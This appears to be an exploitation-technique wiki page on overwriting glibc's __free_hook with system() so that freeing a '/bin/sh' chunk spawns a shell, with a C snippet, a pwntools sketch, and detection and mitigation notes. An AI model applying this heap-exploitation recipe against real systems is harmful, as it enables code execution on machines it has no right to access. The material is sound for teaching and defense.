# __free_hook overwrite

> Overwrite glibc's `__free_hook` function pointer with `system`, then free a chunk containing "/bin/sh" to spawn a shell.

## Mechanism

!!! note
    `__free_hook` is a global function pointer in libc's writable data section.
    On every call, `free(ptr)` checks it and, if non-NULL, calls
    `hook(ptr, caller)` **instead of** the real free path — passing the chunk's
    data pointer as the first argument. It is an unmangled, unguarded pointer:
    no PTR_MANGLE, no integrity check. Whoever can write to it controls a
    one-argument indirect call.

Because the hook receives the *pointer being freed* as its first argument,
the cleanest exploit is `__free_hook = &system` plus a chunk whose contents
start with `"/bin/sh\x00"`. Then `free(p)` becomes `system("/bin/sh")`. This
is more convenient than `__malloc_hook`, whose argument is a size, not a
pointer.

!!! warning
    **`__free_hook` was removed in glibc 2.34** (deprecated with build
    warnings in 2.32). On modern systems the symbol is a no-op compat stub and
    writing to it does nothing. Use this only against glibc ≤ 2.33.

## Walkthrough

Reaching the hook is usually a tcache/fastbin poison that returns an
allocation overlapping `&__free_hook`, then writing `&system`:

```c
// glibc <= 2.33
char *p = malloc(0x20);
strcpy(p, "/bin/sh");            // chunk data = command string

// ... tcache poisoning gives an allocation at &__free_hook ...
char *q = malloc(0x20);          // q == &__free_hook
*(unsigned long *)q = libc_system;

free(p);                         // free -> __free_hook(p) == system("/bin/sh")
```

pwntools sketch using a tcache-poisoning write primitive:

```python
libc.address = leak - libc.sym['puts']        # from an address leak
free_hook   = libc.sym['__free_hook']
system      = libc.sym['system']
tcache_poison(target=free_hook)               # next malloc returns &__free_hook
edit(idx, p64(system))                        # __free_hook = system
edit(binsh_idx, b"/bin/sh\x00")
free(binsh_idx)                               # -> system("/bin/sh")
```

Expected output: a shell (`$`) when `free()` runs.

## Detection

A `__free_hook` that is non-NULL and points outside the legitimate
malloc-debug stubs is anomalous on glibc ≤ 2.33. Hardened allocators and
`MALLOC_CHECK_` were never designed to catch this — the removal in 2.34 was
the real fix.

## Mitigation

- **glibc ≥ 2.34** removed the hook entirely. Debug hooking moved to a
  preloadable `libc_malloc_debug.so.0`.
- On older libc, the dependency is an arbitrary write into libc; ASLR + the
  need for a libc [address leak](address-leak.md) raise the bar but do not
  stop it. Pivot to [exit-handler abuse](run-exit-handlers-abuse.md) or
  [FSOP](file-stream-oriented-programming.md) on modern targets.

## References

- [Securing malloc in glibc: Why malloc hooks had to go (Red Hat Developer)](https://developers.redhat.com/articles/2021/08/25/securing-malloc-glibc-why-malloc-hooks-had-go)
- [WWW2Exec — __malloc_hook & __free_hook (HackTricks)](https://angelica.gitbook.io/hacktricks/binary-exploitation/arbitrary-write-2-exec/aw2exec-__malloc_hook)
